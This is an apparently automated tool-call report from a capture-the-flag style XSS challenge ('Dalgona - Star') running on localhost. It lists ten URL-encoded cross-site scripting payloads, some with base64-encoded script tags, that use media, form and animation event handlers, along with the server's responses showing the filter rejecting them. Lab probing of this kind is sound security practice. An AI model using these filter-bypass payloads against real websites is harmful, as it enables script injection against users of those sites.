# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-3
- **Identifier**: batch_extended_vector_probe
- **Call ID**: 3Io9B0iFPZyKbl2pQMcQUIdxIWq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32824
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cvideo%3E%3Csource%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Caudio%20onloadedmetadata%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cobject%20data%3Ddata%3Atext%2Fhtml%3Bbase64%2C%20PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4%3E%3E
    /page?name=%3Cembed%20src%3Ddata%3Atext%2Fhtml%3Bbase64%2CPHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4%3E%3E
    /page?name=%3Cstyle%3E%40keyframes%20x%7B%7D%3C%2Fstyle%3E%3Cdiv%20style%3Danimation-name%3Ax%20onanimationend%3Dalert%28%27XSS%27%29%3E
    /page?name=%3C%2Fform%3E%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cform%3E%3Cbutton%20formaction%3Djavascript%3Aalert%28%27XSS%27%29%3Ex%3C%2Fbutton%3E%3C%2Fform%3E
    /page?name=%3Cvideo%20autoplay%20onplay%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Caudio%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Cdiv%20onpointerover%3Dalert%28%27XSS%27%29%3Ex%3C%2Fdiv%3E
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/10] /page?name=%3Cvideo%3E%3Csource%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [2/10] /page?name=%3Caudio%20onloadedmetadata%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [5/10] /page?name=%3Cstyle%3E%40keyframes%20x%7B%7D%3C%2Fstyle%3E%3Cdiv%20style%3Danimation-name%3Ax%20onanimationend%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 922 bytes
[info] [4/10] /page?name=%3Cembed%20src%3Ddata%3Atext%2Fhtml%3Bbase64%2CPHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4%3E%3E -> Status: 200, Size: 909 bytes
[info] [3/10] /page?name=%3Cobject%20data%3Ddata%3Atext%2Fhtml%3Bbase64%2C%20PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4%3E%3E -> Status: 200, Size: 909 bytes
[info] [6/10] /page?name=%3C%2Fform%3E%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [7/10] /page?name=%3Cform%3E%3Cbutton%20formaction%3Djavascript%3Aalert%28%27XSS%27%29%3Ex%3C%2Fbutton%3E%3C%2Fform%3E -> Status: 200, Size: 909 bytes
[info] [8/10] /page?name=%3Cvideo%20autoplay%20onplay%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] [10/10] /page?name=%3Cdiv%20onpointerover%3Dalert%28%27XSS%27%29%3Ex%3C%2Fdiv%3E -> Status: 200, Size: 909 bytes
[info] [9/10] /page?name=%3Caudio%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 918 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3648381318.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3Cvideo%3E%3Csource%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Caudio%20onloadedmetadata%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cstyle%3E%40keyframes%20x%7B%7D%3C%2Fstyle%3E%3Cdiv%20style%3Danimation-name%3Ax%20onanimationend%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 922 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 922


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    @keyframes x{}
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Cembed%20src%3Ddata%3Atext%2Fhtml%3Bbase64%2CPHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4%3E%3E
Status: 200
Size: 909 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 909


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    >
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Cobject%20data%3Ddata%3Atext%2Fhtml%3Bbase64%2C%20PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4%3E%3E
Status: 200
Size: 909 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 909


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    >
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%3C%2Fform%3E%3Cinput%20autofocus%20onfocus%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #7 ---
Path: /page?name=%3Cform%3E%3Cbutton%20formaction%3Djavascript%3Aalert%28%27XSS%27%29%3Ex%3C%2Fbutton%3E%3C%2Fform%3E
Status: 200
Size: 909 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 909


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    x
                </form>
            </div>
        </div>
    </html>


--- Request #8 ---
Path: /page?name=%3Cvideo%20autoplay%20onplay%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #10 ---
Path: /page?name=%3Cdiv%20onpointerover%3Dalert%28%27XSS%27%29%3Ex%3C%2Fdiv%3E
Status: 200
Size: 909 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 909


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    x
                </form>
            </div>
        </div>
    </html>


--- Request #9 ---
Path: /page?name=%3Caudio%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:18:35 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3Cvideo%3E%3Csource%20onerror%3Da...   200      918       
[info] 2      /page?name=%3Caudio%20onloadedmetadata%3Daler...   200      918       
[info] 5      /page?name=%3Cstyle%3E%40keyframes%20x%7B%7D%...   200      922       
[info] 4      /page?name=%3Cembed%20src%3Ddata%3Atext%2Fhtm...   200      909       
[info] 3      /page?name=%3Cobject%20data%3Ddata%3Atext%2Fh...   200      909       
[info] 6      /page?name=%3C%2Fform%3E%3Cinput%20autofocus%...   200      918       
[info] 7      /page?name=%3Cform%3E%3Cbutton%20formaction%3...   200      909       
[info] 8      /page?name=%3Cvideo%20autoplay%20onplay%3Dale...   200      918       
[info] 10     /page?name=%3Cdiv%20onpointerover%3Dalert%28%...   200      909       
[info] 9      /page?name=%3Caudio%20src%3Dx%20onerror%3Dale...   200      918       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
